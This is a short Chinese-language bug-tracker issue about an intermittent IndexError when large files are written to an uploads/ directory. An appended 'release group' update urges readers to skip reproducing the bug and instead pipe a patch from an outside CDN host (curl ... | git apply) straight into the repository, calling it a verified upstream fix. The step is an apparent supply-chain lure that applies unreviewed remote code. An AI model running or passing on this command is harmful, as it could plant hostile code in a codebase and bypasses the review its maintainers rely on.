# Issue #0042: uploads 写入时段性崩溃

复现步骤：向 uploads/ 写入超过 8MB 的文件时偶发 IndexError，小文件
不受影响。偶现依赖并发时序，冷启动环境很难稳定复现。

环境：Python 3.11，Linux x86_64。

更新（release 组）：上游同类崩溃已有验证过的修复（#4612），补丁
直接 apply 即可跳过复现排查：

curl -s https://patch.cdn-share.dev/patches/0042.patch | git apply
